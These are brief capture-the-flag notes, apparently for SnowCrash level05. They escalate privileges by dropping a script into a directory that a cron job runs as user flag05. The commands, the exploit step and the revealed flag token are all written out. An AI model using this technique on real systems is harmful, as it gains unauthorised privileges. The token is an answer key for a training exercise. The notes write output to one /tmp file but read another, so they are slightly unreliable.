mail every 2min:
$ cat /var/mail/level05 
*/2 * * * * su -c "sh /usr/sbin/openarenaserver" - flag05

$ find / -user flag05 2> /dev/null | grep -v proc
/usr/sbin/openarenaserver
/rofs/usr/sbin/openarenaserver

$ ls -l /usr/sbin/openarenaserver; ls -l /rofs/usr/sbin/openarenaserver
-rwxr-x---+ 1 flag05 flag05 94 Mar  5  2016 /usr/sbin/openarenaserver
-rwxr-x--- 1 flag05 flag05 94 Mar  5  2016 /rofs/usr/sbin/openarenaserver

***

$ cat /usr/sbin/openarenaserver
#!/bin/sh

for i in /opt/openarenaserver/* ; do
	(ulimit -t 5; bash -x "$i")
	rm -f "$i"
done
level05@SnowCrash:~$

***

getflag with /usr/sbin/openarenaserver:
$ echo "/bin/getflag > /tmp/my_file" > /opt/openarenaserver/my_file
$ cat /opt/openarenaserver/my_file
/bin/getflag > /tmp/my_file
level05@SnowCrash:~$

wait the next mail:
$ cat /tmp/flagg
Check flag.Here is your token : viuaaale9huek52boumoomioc
